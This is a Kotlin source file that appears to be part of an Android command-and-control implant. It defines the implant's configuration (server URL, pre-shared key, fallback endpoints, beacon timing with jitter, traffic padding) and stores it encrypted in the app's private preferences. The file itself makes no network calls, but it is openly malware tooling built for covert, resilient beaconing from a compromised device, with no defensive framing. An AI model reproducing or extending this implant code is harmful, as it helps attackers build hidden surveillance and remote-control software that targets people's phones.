package com.c2.implant.core

import android.content.Context
import kotlinx.serialization.Serializable
import kotlinx.serialization.decodeFromString
import kotlinx.serialization.encodeToString
import kotlinx.serialization.json.Json

@Serializable
data class ImplantConfig(
    val deviceId: String,
    val psk: String,
    val serverUrl: String,
    val routeSeed: String,
    val ratchetSeed: String,
    val fallbackEndpoints: List<String> = emptyList(),
    val beaconMin: Int = 20,
    val beaconMax: Int = 1200,
    val jitterPct: Double = 0.4,
    val padAlignment: Int = 1024,
    val attestationAudience: String = "",
    val protocolVersions: List<Int> = listOf(3, 4),
)

object ConfigStore {
    private const val PREFS = "implant_config_v1"
    private const val KEY = "blob"
    private val json = Json { ignoreUnknownKeys = true }

    fun save(ctx: Context, cfg: ImplantConfig) {
        val enc = SecureStore.encrypt(
            ctx,
            json.encodeToString(cfg).toByteArray()
        )
        ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE)
            .edit()
            .putString(
                KEY,
                android.util.Base64.encodeToString(enc, android.util.Base64.NO_WRAP)
            )
            .apply()
    }

    fun load(ctx: Context): ImplantConfig? {
        val s = ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE)
            .getString(KEY, null) ?: return null
        return try {
            val raw = android.util.Base64.decode(s, android.util.Base64.NO_WRAP)
            val dec = SecureStore.decrypt(ctx, raw) ?: return null
            json.decodeFromString<ImplantConfig>(dec.decodeToString())
        } catch (_: Exception) {
            null
        }
    }

    fun exists(ctx: Context): Boolean =
        ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).contains(KEY)
}